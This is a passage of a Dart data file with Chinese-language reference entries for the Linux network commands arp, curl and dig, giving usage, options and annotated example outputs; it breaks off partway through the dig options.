import '../models/command.dart';

final List<LinuxCommand> networkCommands = [
  LinuxCommand(
    name: 'arp',
    category: CategoryId.network,
    function: '查看并管理内核的 ARP 缓存表',
    basicUsage: '''```bash
arp [-vn] [-H 类型] [-i 接口] [-ae] [主机名]
arp [-v] [-i 接口] -d 主机名 [pub]
arp [-v] [-H 类型] [-i 接口] -s 主机名 硬件地址 [temp]
arp [-v] [-H 类型] [-i 接口] -s 主机名 硬件地址 [netmask 掩码] pub
arp [-vnD] [-H 类型] [-i 接口] -f [文件]
```

arp 用来查看和修改系统内核保存的 IPv4 邻居缓存，也就是常说的 ARP 缓存表。ARP 协议的作用是把一个 IPv4 地址解析成同一局域网内对应的网卡物理地址（MAC 地址），解析出来的结果会被暂存在这张表里，下次再和同一地址通信时就不必重复询问。直接运行 arp 会列出当前缓存的全部条目，每行给出一个 IP 地址、它对应的 MAC 地址、硬件类型、标志和所属网卡，网络的连通性排查经常从这里开始。

表里有两种重要条目。动态条目是系统通信时自动学习到的，带 C（complete）标志，会在一段时间后过期被清除；静态条目是手工添加的，带 M（permanent）标志，会一直保留直到被删除或系统重启。删除用 -d 加地址，添加用 -s 加地址和 MAC，这两类写操作都需要 root 或相应的网络管理权限。静态绑定常用于固定关键设备的地址映射，避免被伪造的 ARP 应答篡改。

输出格式有两类：-e 使用带固定列的 Linux 风格，字段整齐便于阅读；-a 使用 BSD 风格，写成"主机名 (IP) at MAC [ether] on 接口"的形式。默认会尝试把 IP 反解析成主机名，若 DNS 或 hosts 文件里没有对应名字就显示问号，加上 -n 可以强制只显示数字地址，这样又快又不会被解析失败干扰。还可以用 -i 限定只查看或操作某个网卡上的条目，用 -H 指定硬件类型，用 -f 从一个文件批量添加条目。''',
    options: '''- `-a`：使用 BSD 风格的交替输出格式，没有固定列。每条写成 `主机名 (IP地址) at 硬件地址 [硬件类型] on 接口` 的形式，习惯 BSD 风格输出的人常用它。

- `-e`：使用 Linux 默认风格输出，带固定列，表头为 Address、HWtype、HWaddress、Flags Mask、Iface。列对齐，适合快速扫读和用脚本按列提取。

- `-n` / `--numeric`：以数字形式显示地址，不尝试把 IP 反解析成主机名，也不把其他名字做符号化。排查时推荐加上，输出更快且不会因为解析不到而显示问号。

- `-d 主机名`：删除 ARP 表中的指定条目，必须给出的参数会被解析成 IP 地址后再按地址查找。需要 root 或网络管理权限；若给的是主机名，会先把它解析成 IP。可配合 -i 限定接口。

- `-s 主机名 硬件地址`：新建一条静态（永久）条目。硬件地址的格式取决于硬件类型，以太网是 6 字节十六进制、用冒号分隔，例如 00:11:22:33:44:55。若不加 temp 和 pub 等标志，条目会作为永久记录保存。需要相应权限。

- `-s 主机名 硬件地址 temp`：创建临时条目，区别于默认的永久条目。临时条目会像动态学习到的记录一样有过期时间。

- `-s 主机名 硬件地址 [netmask 掩码] pub`：创建带发布（publish）标志的代理 ARP 条目，让本机代替目标地址回答 ARP 请求。指定 netmask 可以对整个网段做代理，但这不是推荐做法，仅在旧内核或特殊场景下有用。

- `-i 接口` / `--device 接口`：选择网卡。转储缓存时只显示匹配该接口的条目；添加永久或临时条目时把它与该接口关联，不指定则由内核根据路由表推断；发布条目时指定的是回应 ARP 请求的那个接口。注意它应不同于 IP 数据报实际路由出去的接口。

- `-v` / `--verbose`：显示详细过程信息，告诉你 arp 正在做什么，常用于确认删除或添加操作是否按预期执行。

- `-H 类型` / `--hw-type 类型` / `-t 类型`：指定要检查或设置的硬件类型，默认是 ether（硬件编码 0x01，IEEE 802.3 以太网）。其他可选值包括 arcnet、pronet、ax25、netrom 等网络技术。

- `-D` / `--use-device`：在创建条目时，用后面给出的接口名代替硬件地址参数，arp 会取该接口的 MAC 地址填入表项。这通常是用本机某接口为自己设置代理 ARP 条目的最佳方式。

- `-f 文件` / `--file 文件`：与 -s 类似，但地址信息从文件读取，适合一次设置大量条目。文件每行写一个主机名和硬件地址，用空白分隔，还可以使用 pub、temp、netmask 等标志；不指定文件名时默认读取 /etc/ethers。''',
    examples: '''**查看 ARP 缓存表并逐字段解释**

用 -e 得到带固定列的输出，字段含义如下。

```bash
arp -e
```

输出：

```
Address                  HWtype  HWaddress           Flags Mask            Iface
192.168.1.1              ether   00:11:22:33:44:55   C                     eth0
192.168.1.10             ether   aa:bb:cc:dd:ee:ff   C                     eth0
192.168.1.200            ether   00:1a:2b:3c:4d:5e   CM                    eth0
```

逐字段解释：Address 是条目的 IPv4 地址；HWtype 是硬件类型，ether 表示以太网；HWaddress 是该地址对应的 MAC 地址，形式为六个十六进制字节以冒号分隔；Flags 给出条目标志，C（complete）表示这是一条完整的动态条目，M（permanent）表示是手工设置的永久条目，P（published）表示代理 ARP 条目，上面第三行的 CM 同时具备完整和永久两个标志；Mask 是网络掩码，通常留空；Iface（即接口名 Ifname）指明该条目属于哪块网卡，这里是 eth0。

**用 BSD 风格显示缓存**

-a 输出的是交替格式，没有固定列。

```bash
arp -a
```

输出：

```
gateway (192.168.1.1) at 00:11:22:33:44:55 [ether] on eth0
? (192.168.1.10) at aa:bb:cc:dd:ee:ff [ether] on eth0
```

每行依次是主机名或问号、括号里的 IP 地址、at 后面的 MAC 地址、方括号里的硬件类型，以及 on 后面的接口名。第一行的 gateway 是 192.168.1.1 解析出的名字，第二行解析不到名字所以显示问号；结合实际含义，这几项分别对应固定列格式里的 Address、HWtype、HWaddress 和 Ifname。

**只显示数字地址**

-n 避免反解析主机名，输出更快也更稳定。

```bash
arp -an
```

输出：

```
? (192.168.1.1) at 00:11:22:33:44:55 [ether] on eth0
? (192.168.1.10) at aa:bb:cc:dd:ee:ff [ether] on eth0
```

与上一例相比，gateway 也变成了问号，说明不再做名称解析。写脚本处理 ARP 表时建议总是加 -n。

**查询某个特定地址的条目**

在命令后跟上主机名或 IP，只显示对应条目。

```bash
arp -n 192.168.1.1
```

输出：

```
Address                  HWtype  HWaddress           Flags Mask            Iface
192.168.1.1              ether   00:11:22:33:44:55   C                     eth0
```

若该地址不在缓存中，通常只会输出表头或没有结果，说明本机近期没有和它通信过。

**只看某块网卡上的条目**

-i 限定接口，适合多网卡机器。

```bash
arp -i eth0 -e
```

输出只包含 eth0 上的条目，其他接口（如 eth1、wlan0）的记录被过滤掉。若接口不存在，命令会报错。

**删除一条 ARP 缓存记录**

-d 按 IP 地址删除条目，需要 root 权限。

```bash
sudo arp -d 192.168.1.10
```

执行成功通常没有输出，可再加 -v 查看操作过程。删除后再次通信时系统会重新发起 ARP 请求学习该地址，这在处理 IP 变更后 MAC 对不上的问题时很有用。

**删除指定接口上的条目**

-i 与 -d 合用，避免误删其他接口上的同名地址记录。

```bash
sudo arp -i eth0 -d 192.168.1.10
```

该命令只删除 eth0 上对应地址的条目；若其他接口有相同 IP 的条目，不受影响。它也能匹配已发布和永久条目。

**添加静态 ARP 绑定**

-s 把 IP 与 MAC 固定下来，防止被动态学习覆盖。

```bash
sudo arp -s 192.168.1.200 00:1a:2b:3c:4d:5e
```

添加后查看：`arp -n 192.168.1.200` 会显示带 M 标志的永久条目。绑定到网关等关键地址可以减少 ARP 欺骗的影响，但设备更换网卡后必须手工更新。

**添加临时条目**

给 -s 加上 temp，使条目像动态记录一样可以过期。

```bash
sudo arp -s 192.168.1.201 00:1a:2b:3c:4d:5e temp
```

查看时该条目的标志中不会出现 M，系统会在其老化后清除。

**添加代理 ARP 条目**

pub 让本机代替某个地址回答 ARP 请求。

```bash
sudo arp -s 192.168.1.50 00:1a:2b:3c:4d:5e pub
```

查看时该条目带 P 标志。若还需对整个网段代理，可追加 netmask，例如 `sudo arp -s 192.168.1.50 00:1a:2b:3c:4d:5e netmask 255.255.255.0 pub`；不过这不是推荐做法。

**用接口自己的 MAC 建立条目**

-D 用指定接口的硬件地址代替手写 MAC。

```bash
sudo arp -i eth0 -Ds 192.168.1.2 eth1 pub
```

示例中在 eth0 上用 eth1 的 MAC 地址为 192.168.1.2 建立代理条目，即对这个地址的 ARP 请求会用 eth1 的 MAC 回答。写本机相关条目时不必手工查 MAC，比较省事。

**指定硬件类型**

-H 告诉 arp 检查或设置哪种硬件类型的条目。

```bash
arp -H ether -n
```

这里明确指定以太网类型，等同于默认行为。若处理的是 arcnet、ax25 等其他网络技术，可把 ether 换成相应名称，例如 `arp -H ax25 -n`。

**从文件批量添加条目**

-f 适合一次性配置大量静态映射。

```bash
sudo arp -f /etc/ethers
```

/etc/ethers 每行写一个 IP 或主机名和对应的 MAC，用空白分隔，例如 `192.168.1.200 00:1a:2b:3c:4d:5e`。不指定文件名时默认也读取 /etc/ethers。文件里还可以使用 pub、temp、netmask 等标志。

**查看操作的详细过程**

-v 让 arp 说明自己在做什么。

```bash
sudo arp -v -s 192.168.1.202 00:1a:2b:3c:4d:5e
```

输出会给出设置条目的详细提示，便于确认硬件地址格式、接口选择是否正确；删除时同样可以用 -v 观察过程。

**用长选项完成等价操作**

长选项与短选项作用一致，可读性更好。

```bash
arp --numeric --device eth0
```

该命令等同于 `arp -n -i eth0`，只以数字形式显示 eth0 上的缓存条目。类似的还有 --verbose、--hw-type、--use-device 和 --file，分别对应 -v、-H、-D 和 -f。''',
  ),
  LinuxCommand(
    name: 'curl',
    category: CategoryId.network,
    function: '在命令行发起网络请求并按用户意图传输数据',
    basicUsage: '''```bash
curl [选项] <URL>...
```

curl 是一个把网址变成数据的搬运工。你在命令行给出一个 URL，它就去把那个地址对应的资源取回来，默认直接打印到屏幕上。比如访问一个网页，它会把服务器返回的 HTML 原样输出到终端；下载一个文件，它会把文件字节流送到标准输出或磁盘。它本身不解析也不渲染内容，只忠实地传输，因此特别适合在脚本里自动化地抓取、提交和检查网络资源。

它支持的协议远不止 HTTP，还包括 HTTPS、FTP、SFTP、SCP、TFTP、LDAP、SMTP、POP3、IMAP、FILE 等一大串，但日常绝大多数场景还是围绕 HTTP 和 HTTPS 展开，所以理解它的重点应放在 HTTP 请求上：你可以指定请求方法、添加请求头、提交表单和 JSON、携带 Cookie、做认证、跟随重定向，这些能力让它既能当浏览器用，也能当 API 调试客户端用。

curl 的默认行为是把响应主体写到标准输出，把进度和诊断信息写到标准错误。这个分工很关键：正因为主体走标准输出，你才能用大于号把结果重定向进文件，或用管道交给其他命令继续处理；而进度信息走标准错误，所以不会污染你重定向保存的数据。如果想知道请求过程中发生了什么，加上 -v 就能看到从建立连接、TLS 握手，到发出的请求头、收到的响应头这一整套细节，这是排查网络问题最常用的手段。

使用中有几个要点值得记住。一是 curl 默认不会自动跟随 HTTP 重定向，服务器返回 301、302 时它只会把响应头吐出来，需要显式加 -L 才会继续跳转。二是命令行参数里的用户名密码在进程列表中是可见的，涉及敏感凭据时更稳妥的做法是从文件或标准输入读取。三是它对失败的 HTTP 状态码（如 404、500）默认是正常结束，不会因此返回非零退出码，脚本里要判断成败通常加 -f 让它把 4xx、5xx 当作错误。四是所有超时和重试行为都需要主动设置，默认情况下遇到网络卡顿可能长时间挂起。''',
    options: '''- `-X <方法>` / `--request <方法>`：指定 HTTP 请求方法。默认 GET，加 `-X POST` 改用 POST，`-X PUT`、`-X DELETE` 同理。注意它只改方法字符串，要真正带上请求体还需配合 -d 或 --data。

- `-d <数据>` / `--data <数据>`：以 POST 方式提交数据，默认 Content-Type 是 application/x-www-form-urlencoded，参数形如 `name=alice&age=20`。一旦用了 -d，请求方法会自动变成 POST，所以多数时候不必再写 -X POST。

- `--data-urlencode <数据>`：与 -d 类似，但会自动对数据做 URL 编码，适合值里含空格、中文、`&`、`=` 等特殊字符的场景。写法上是 `key=value`，curl 负责把 value 编码成安全形式。

- `-F <字段=内容>` / `--form <字段=内容>`：以 multipart/form-data 方式提交，专门用来上传文件，例如 `-F "avatar=@photo.jpg"`，`@` 前缀表示后面是本地文件路径，它会自动设置正确的 Content-Type 边界。

- `-H <请求头>` / `--header <请求头>`：添加或替换请求头，例如 `-H "Content-Type: application/json"`、`-H "Authorization: Bearer xxx"`。要删除某个默认头，用 `"头名:"` 这种空值写法。

- `-o <文件>` / `--output <文件>`：把响应主体写入指定文件，而不是打印到屏幕。文件名由你决定，这是它和 -O 的区别。

- `-O` / `--remote-name`：把响应按服务器提供的文件名保存到当前目录，名字取自 URL 最后一段或 Content-Disposition 头，多个 URL 时各自用各自的远端名字保存。

- `-L` / `--location`：跟随重定向。服务器返回 3xx 并给出 Location 时，curl 会继续请求新地址，默认最多跟随 50 次，可用 `--max-redirs` 调整。

- `-I` / `--head`：只请求响应头，等价于用 HEAD 方法。它不会下载主体，适合快速确认资源是否存在、服务器类型、Content-Length 等元信息。

- `-u <用户:密码>` / `--user <用户:密码>`：提供 HTTP Basic 认证凭据，curl 会把它转成 Authorization 头。只写用户名不写密码时，curl 会交互式提示输入，更安全。

- `-b <数据或文件>` / `--cookie <数据或文件>`：发送 Cookie。可以直接给 `name=value` 字符串，也可以给一个由 -c 生成的 Cookie 文件。

- `-c <文件>` / `--cookie-jar <文件>`：把服务器通过 Set-Cookie 发来的 Cookie 写入指定文件，供后续请求用 -b 读回，从而维持会话。

- `-k` / `--insecure`：跳过 SSL 证书校验，允许连接自签名或过期证书的 HTTPS 站点。它只用于测试环境，因为放弃校验意味着无法确认对方身份，有中间人风险。

- `-v` / `--verbose`：详细模式，把连接过程、TLS 握手、请求头、响应头都打印到标准错误，排查请求为什么失败时它是第一选择；再多一层 `--trace` 还能看到完整数据。

- `-s` / `--silent`：静默模式，不输出进度和错误信息，常用于脚本里只想拿数据、不想看到干扰输出的场合，但失败时也完全没有提示。

- `-S` / `--show-error`：与 -s 搭配，静默掉进度但保留错误信息，即 `curl -sS`，这样脚本既能保持输出干净，又不会在出错时一头雾水。

- `-w <格式>` / `--write-out <格式>`：请求结束后按指定格式打印统计信息，如 `%{http_code}` 状态码、`%{time_total}` 总耗时、`%{size_download}` 下载字节数，写进脚本做健康检查很方便。

- `-D <文件>` / `--dump-header <文件>`：把响应头写入文件，便于事后检查，与 -o（保存主体）配合可以一次拿到头和体。

- `--connect-timeout <秒>`：限制建立连接的等待时间。DNS 解析成功但连不上主机时，到时即放弃，避免长时间卡在 TCP 握手。

- `--max-time <秒>` / `-m`：限制整个请求的总时长，包括连接、传输和响应，超时后 curl 主动退出，是防止脚本挂死的常用保护。

- `-A <字符串>` / `--user-agent <字符串>`：设置 User-Agent 头，告诉服务器客户端的身份。有些站点会根据 UA 返回不同内容，模拟浏览器时需要它。

- `-e <URL>` / `--referer <URL>`：设置 Referer 头，表明请求是从哪个页面跳转过来的，部分资源会校验来源，需要伪造来源时用到。

- `--compressed`：告知服务器自己支持 gzip、deflate、br 等压缩，并自动解压响应，对文本类资源能显著减少传输量。

- `--resolve <主机:端口:IP>`：把某个域名临时解析到指定 IP，不改系统的 DNS 或 hosts 设置，用来测试尚未生效的解析或直连某台后端机器。

- `--retry <次数>`：遇到瞬时错误（超时、5xx、连接中断等）时自动重试指定次数，默认每次之间等待 1 秒，可用 `--retry-delay` 调整间隔。

- `-f` / `--fail`：让 HTTP 4xx、5xx 错误返回非零退出码，而不是把错误页面当成功内容返回，便于脚本判断成败。

- `-v` 的详细输出里，以 `*`、`>`、`<` 开头的行分别代表不同类型的信息：`*` 是 curl 自己的状态说明（连接、握手、证书），`>` 是发出的请求头，`<` 是收到的响应头，理解这个规律就能读懂整个交互过程。''',
    examples: '''**获取一个网页并在屏幕上显示内容**

最简单的用法，直接把 URL 交给 curl，响应主体就打印到终端。

```bash
curl https://example.com
```

输出（HTML 片段，实际内容取决于站点）：

```
<!doctype html>
<html>
<head>
    <title>Example Domain</title>
</head>
<body>
    <div>
        <h1>Example Domain</h1>
        <p>This domain is for use in illustrative examples.</p>
    </div>
</body>
</html>
```

**把响应保存到指定文件**

用 -o 把下载内容写入文件，文件名由你决定。

```bash
curl -o page.html https://example.com
wc -c page.html
```

输出：

```
1256 page.html
```

**按服务器给的文件名保存**

用 -O 时 curl 从 URL 末段取出文件名，省去自己命名的麻烦。

```bash
curl -O https://example.com/images/logo.png
ls -l logo.png
```

输出：

```
-rw-r--r-- 1 user user 20480 logo.png
```

**只查看响应头**

用 -I 发 HEAD 请求，不下载正文，适合快速判断资源是否存在、是什么类型。

```bash
curl -I https://example.com
```

输出：

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 1256
Server: ECS (dcb/7F83)
Date: Mon, 15 Jan 2024 03:12:45 GMT
```

逐行看：第一行是 HTTP 版本和状态码，200 表示成功；Content-Type 告诉浏览器正文是 HTML；Content-Length 是正文字节数；Server 是服务器软件标识；Date 是服务器时间。

**跟随重定向拿到最终内容**

加 -L 后遇到 301、302 会继续请求新地址，否则默认只停在跳转提示页。

```bash
curl -L http://example.com
```

输出仍然是最终页面的 HTML；若不加 -L，可能只得到下面这样的跳转提示：

```
<html>
<head><title>301 Moved Permanently</title></head>
<body><h1>Moved Permanently</h1>
<p>The document has moved <a href="https://example.com/">here</a>.</p></body>
</html>
```

**用详细模式观察完整请求过程**

这是排查网络问题最常用的命令，-v 会把连接、TLS 握手、请求头、响应头全部展开。以 HTTPS 为例。

```bash
curl -v https://example.com -o /dev/null
```

输出到标准错误的内容（节选）：

```
*   Trying 93.184.216.34:443...
* Connected to example.com (93.184.216.34) port 443 (#0)
* ALPN, offering h2
* ALPN, offering http/1.1
* TLSv1.3 (OUT), TLS handshake, Client hello (1):
* TLSv1.3 (IN), TLS handshake, Server hello (2):
* TLSv1.3 (IN), TLS handshake, Certificate (11):
* TLSv1.3 (IN), TLS handshake, CERT verify (15):
* TLSv1.3 (IN), TLS handshake, Finished (20):
* TLSv1.3 (OUT), TLS handshake, Finished (20):
* SSL connection using TLSv1.3 / TLS_AES_256_GCM_SHA384
* ALPN, server accepted to use http/1.1
* Server certificate:
*  subject: C=US; ST=California; CN=www.example.org
*  start date: Oct 21 03:00:00 2024 GMT
*  expire date: Oct 20 02:59:59 2026 GMT
*  subjectAltName: host "example.com" matched cert\u0027s "example.com"
*  issuer: C=US; O=DigiCert Inc; CN=DigiCert TLS RSA SHA256 2020 CA1
*  SSL certificate verify ok.
> GET / HTTP/1.1
> Host: example.com
> User-Agent: curl/7.81.0
> Accept: */*
>
< HTTP/1.1 200 OK
< Content-Type: text/html; charset=UTF-8
< Content-Length: 1256
< Server: ECS (dcb/7F83)
<
{ [1256 bytes data]
* Connection #0 to host example.com left intact
```

逐段解释如下。第一段是连接建立：`Trying 93.184.216.34:443` 表示域名已解析出 IP 并准备连 443 端口，`Connected to ... port 443 (#0)` 表示 TCP 三次握手成功，#0 是这次连接的编号，方便多条连接时区分。

第二段是 SSL 握手：`Client hello` 是客户端发起握手，`Server hello`、`Certificate`、`Finished` 是服务端依次回应；`TLSv1.3` 说明用的是 TLS 1.3 协议，`TLS_AES_256_GCM_SHA384` 是协商出的加密套件；`ALPN` 两行显示客户端同时提供 h2 和 http/1.1，服务端最终选了 http/1.1。`Server certificate` 段列出证书使用者、有效期和颁发者，`subjectAltName ... matched` 与 `SSL certificate verify ok` 表明域名匹配且证书校验通过，这正是 -k 会跳过的安全检查。

第三段是发出的请求头，以 `>` 开头：`GET / HTTP/1.1` 是请求方法和路径，`Host` 指明目标主机，`User-Agent` 是 curl 的默认标识，`Accept: */*` 表示接受任意类型。第四段是收到的响应头，以 `<` 开头，含义同前面 -I 的输出。`{ [1256 bytes data]` 是 curl 对正文的占位提示，最后一行说明连接保持未关闭。

**用 POST 提交表单数据**

-d 会带着请求体提交，并自动把方法设为 POST。

```bash
curl -d "name=alice&age=20" https://httpbin.org/post
```

输出（JSON，服务器回显提交的内容）：

```
{
  "args": {},
  "data": "",
  "form": {
    "age": "20",
    "name": "alice"
  },
  "headers": {
    "Content-Type": "application/x-www-form-urlencoded"
  }
}
```

form 字段就是刚才提交的键值对，Content-Type 显示默认的表单编码类型。

**提交含特殊字符的数据**

用 --data-urlencode 让 curl 自动转义，避免空格、中文、`&` 等破坏请求。

```bash
curl --data-urlencode "q=hello world" --data-urlencode "city=北京" https://httpbin.org/post
```

输出中 form 字段为：

```
"form": {
  "city": "北京",
  "q": "hello world"
}
```

值里的空格和中文都被正确保留并回显；若用普通 -d，空格要先手动编码成 `%20`。

**以 multipart 方式上传文件**

-F 用于文件上传，`@` 前缀表示读取本地文件。

```bash
curl -F "username=alice" -F "avatar=@photo.jpg" https://httpbin.org/post
```

输出中的关键部分：

```
"form": {
  "username": "alice"
},
"files": {
  "avatar": "data:image/jpeg; base64,..."
}
```

files 字段表明文件已作为独立部分上传，Content-Type 是自动生成的 multipart/form-data 加边界字符串。

**发送自定义请求头**

用 -H 添加所需的头，常见于调用需要认证或指定数据格式的 API。

```bash
curl -H "Content-Type: application/json" -H "Authorization: Bearer token123" \\
     -d \u0027{"name":"alice"}\u0027 https://api.example.com/users
```

输出（服务端返回的 JSON）：

```
{"id": 101, "name": "alice", "created": "2024-01-15T03:20:00Z"}
```

这里 -H 指定了 JSON 类型和令牌，-d 提交的是 JSON 字符串，因此服务端按 JSON 解析。

**指定请求方法 PUT 和 DELETE**

用 -X 改变方法，适合操作遵循 REST 风格的资源。

```bash
curl -X PUT -H "Content-Type: application/json" -d \u0027{"name":"bob"}\u0027 https://api.example.com/users/101
curl -X DELETE https://api.example.com/users/101
```

第一条通常返回更新后的资源或 200，第二条成功时返回 204 且无正文。要注意 -X 只改方法字符串，真正携带数据仍靠 -d。

**使用 Basic 认证访问受保护资源**

-u 让 curl 自动生成 Authorization 头。

```bash
curl -u alice:secret https://api.example.com/private
```

输出：

```
{"message": "welcome, alice"}
```

若只写 `-u alice`，curl 会停下来提示你输入密码，避免密码出现在命令行历史中。

**用 Cookie 维持会话**

先用 -c 把登录后的 Cookie 存进文件，再用 -b 带上它访问需要登录的页面。

```bash
curl -c cookies.txt -d "user=alice&pass=123" https://example.com/login
curl -b cookies.txt https://example.com/dashboard
```

第一条把服务器 Set-Cookie 的内容写入 cookies.txt，第二条读取该文件携带 Cookie。cookies.txt 内容大致如下：

```
# Netscape HTTP Cookie File
.example.com  TRUE  /  FALSE  1705315200  session  abc123def456
```

**跳过证书校验访问自签名站点**

-k 允许连接证书不被信任的 HTTPS 服务，仅用于测试环境。

```bash
curl -k https://self-signed.example.com
```

输出是站点正文，但请记住此时无法确认对方身份，绝不应在生产或有敏感数据的场景使用。

**静默模式配合错误提示用于脚本**

-sS 组合既保持输出干净，又在失败时给出错误信息。

```bash
curl -sS https://api.example.com/health
```

正常时只输出健康状态 JSON，失败时（如连接拒绝）会在标准错误打印：

```
curl: (7) Failed to connect to api.example.com port 443 after 12 ms: Connection refused
```

**获取 HTTP 状态码和耗时等统计**

-w 按格式模板在请求结束后输出统计值，适合监控和巡检。

```bash
curl -s -o /dev/null -w "status=%{http_code} time=%{time_total}s size=%{size_download}\\n" https://example.com
```

输出：

```
status=200 time=0.234s size=1256
```

三个占位符分别给出状态码、总耗时和下载字节数，这里 -o /dev/null 丢弃正文，只保留统计行。

**把响应头单独保存下来**

-D 把响应头写入文件，常和 -o 搭配实现头、体分离。

```bash
curl -D headers.txt -o body.html https://example.com
head -n 3 headers.txt
```

输出：

```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Content-Length: 1256
```

**设置连接与总超时防止脚本挂死**

两个超时选项分别限制建连时间和整体耗时。

```bash
curl --connect-timeout 5 --max-time 30 https://example.com/slow-api
```

若 5 秒内连不上主机，或整个请求超过 30 秒未完成，curl 就会放弃退出，避免脚本无限等待。

**临时把域名解析到指定 IP**

--resolve 用于测试未生效的 DNS 或直连某台后端，不改系统配置。

```bash
curl --resolve api.example.com:443:192.168.1.50 https://api.example.com/
```

输出来自 192.168.1.50 这台机器而不是域名正常指向的地址，注意端口和 IP 要与 URL 中的协议端口一致（HTTPS 为 443）。

**网络抖动时自动重试**

--retry 让 curl 在遇到超时或 5xx 时自动重来。

```bash
curl --retry 3 --retry-delay 2 --max-time 10 https://example.com/unstable
```

最多重试 3 次、每次间隔 2 秒、单次请求限时 10 秒，适合在不太稳定的网络里跑批处理任务。

**自定义 User-Agent 与 Referer**

用 -A 和 -e 伪装浏览器身份和来源页面。

```bash
curl -A "Mozilla/5.0 (X11; Linux x86_64)" -e "https://www.google.com/" https://example.com
```

有些站点据此决定返回桌面版页面或允许访问资源，服务端看到的 User-Agent 和 Referer 就是你指定的值。

**启用压缩传输节省流量**

--compressed 声明支持压缩并自动解压。

```bash
curl --compressed -H "Accept-Encoding: gzip, deflate, br" https://example.com/large-text
```

响应头里会出现 `Content-Encoding: gzip`，curl 收到后自动解压，正文仍是明文，而网络上实际传输的字节数大大减少。''',
  ),
  LinuxCommand(
    name: 'dig',
    category: CategoryId.network,
    function: '向 DNS 域名服务器发起查询并完整显示应答细节',
    basicUsage: '''```bash
dig [@服务器] [-b 地址[#端口]] [-c 类别] [-f 文件] [-h] [-k 密钥文件] [-m] [-n] [-p 端口] [-q 名称] [-t 类型] [-x 地址] [-y [hmac:]名称:密钥] [-4|-6] [名称] [类型] [类别] [+查询选项...]
```

dig 是一个直接和 DNS 域名服务器对话的查询工具。你把要查的域名交给它，它就把查询发出去，再把服务器返回的应答原原本本地摊在你面前。最常见的调用是 dig 加一个域名，例如 dig example.com，此时它会查询该域名的 A 记录，也就是IPv4 地址；如果加上类型参数，比如 dig example.com MX，就能改查邮件交换记录，TXT、NS、CNAME、AAAA、SOA 等各种记录类型都可以这样查。它的输出不像简单工具只给一个结果，而是把应答拆成若干段落完整展示，所以排障时能看到答案来自哪里、是否被缓存、服务器有没有开启递归等关键线索。

默认情况下，dig 会读取本机 /etc/resolv.conf 里列出的名称服务器并把查询依次发给它们；如果不指定任何参数直接敲 dig，它会查询根域「.」的 NS 记录。如果你想绕过本机缓存、直接问某台权威服务器，就在最前面用 @ 加上服务器地址，例如 dig @8.8.8.8 example.com。当域名带的点数不足、被当成相对名称时，是否套用 /etc/resolv.conf 里的搜索后缀由 +search 控制，而默认是不套用的；给名称末尾补一个点（如 example.com.）即可明确表示绝对名称。

dig 的输出既能看得细，也能收得很短。用 +short 可以把冗长的分段输出压成一行答案，非常适合脚本里直接取 IP；用 +noall 关掉所有显示项、再配合 +answer 等开关，就能精确拼出自己想要的字段。排障解析链路时 +trace 会从根服务器开始一步步追踪委派过程，而 +recurse 与 +norecurse 可以分别打开和关闭查询里的递归标志，用来对比递归服务器与权威服务器 answering 的差异。此外它还支持批量模式（-f 从文件逐行读查询）、指定源地址（-b）、非标准端口（-p）、指定 IPv4 或 IPv6 传输（-4/-6）以及 DNSSEC 相关查询，足以覆盖从日常查记录到专业诊断的各种场景。''',
    options: '''- `@服务器`：放在命令最前面，指定要查询的 DNS 服务器，可以是主机名、IPv4 地址或 IPv6 地址。写主机名时 dig 会先把它解析成地址再发查询；不写则使用 /etc/resolv.conf 中列出的服务器。想绕过本地缓存、验证某台权威服务器是否已生效时常用它，例如 dig @8.8.8.8 example.com。
- `-b 地址[#端口]`：设置查询使用的源 IP 地址，必须是本机某个网络接口上的合法地址，或 0.0.0.0、::。可在地址后追加 #端口 指定源端口。多网卡机器上想明确从某个接口发出查询时会用到。
- `-c 类别`：设置查询类别，默认是 IN（Internet），也可指定 CH（Chaosnet）、HS（Hesiod）等。查询 version.bind、hostname.bind 这类 Chaosnet 记录时会用 -c CH。
- `-f 文件`：进入批处理模式，从指定文件逐行读取查询请求，每行格式与命令行查询相同。需要一次性查询大量域名时非常方便。
- `-h`：打印命令行参数与选项的简要摘要后退出，忘记某个选项写法时可以快速查看。
- `-k 密钥文件`：指定 TSIG 密钥文件，用事务签名对发出的查询和收到的应答做签名与验证，常用于向支持 TSIG 的服务器做安全查询或区域传送。
- `-m`：开启内存使用调试，把内存分配情况输出到标准错误，主要用于排查 dig 自身的内存问题，日常查询用不到。
- `-n`：在较旧的 BIND 9 版本中是 nibble（半字节）开关，让 IPv6 反向查询改用 RFC1886 定义的 IP6.INT 域和半字节标签格式，而默认使用 IP6.ARPA。新版本把同一含义改写为 -i。由于 IP6.ARPA 已是标准做法，这个选项现在很少用到。
- `-p 端口`：指定查询发往服务器的目标端口，代替标准 DNS 端口 53。用于测试监听在非标准端口上的名称服务器，例如 dig -p 5353 @127.0.0.1 example.com。
- `-q 名称`：显式设置查询名称。当名称是以 - 开头的特殊字符串、或想把它与其他参数清楚区分开时，用 -q 避免被误认为选项。
- `-t 类型`：设置查询的记录类型，可以是 BIND 9 支持的任意有效类型，默认 A。类型写成 AXFR 表示请求完整区域传送，写成 ixfr=N 表示请求从序列号 N 之后的增量区域传送。
- `-x 地址`：反向查询的简写形式。给定 IPv4 或 IPv6 地址后，dig 会自动构造反向查询名（IPv4 为倒序加 in-addr.arpa，IPv6 为半字节加 ip6.arpa），并把类型设为 PTR、类别设为 IN，无需再手工写名称和类型。
- `-y [hmac:]名称:密钥`：在命令行直接给出 TSIG 密钥。hmac 为签名算法（默认 HMAC-MD5），名称是密钥名，密钥是 base64 字符串。注意在多用户系统上，密钥可能出现在 ps 输出和 shell 历史里，更安全的做法是改用 -k 从文件读取。
- `-4`：强制只使用 IPv4 作为查询传输，解析 @服务器 的主机名时也只看 A 记录。
- `-6`：强制只使用 IPv6 作为查询传输，解析 @服务器 的主机名时也只看 AAAA 记录。
- `+short` / `+noshort`：切换精简答案格式。开启后只输出答案的核心内容（如 IP 地址），省去所有分段与统计信息，适合脚本取值；默认关闭。该选项作用于全局，不能在单次查询里临时覆盖。
- `+noall` / `+all`：一次性清除或设置所有显示标志。+noall 把 HEADER、QUESTION、ANSWER、AUTHORITY、ADDITIONAL、统计等显示项全部关掉，常与 +answer、+short 等搭配，从零开始精确拼装输出。
- `+trace` / `+notrace`：开启后从根名称服务器开始做迭代查询，沿着委派路径一路跟随 referral，显示每一级服务器的应答，用来观察域名解析的完整链路。开启时递归会自动关闭，且会自动带上 +dnssec。默认关闭。
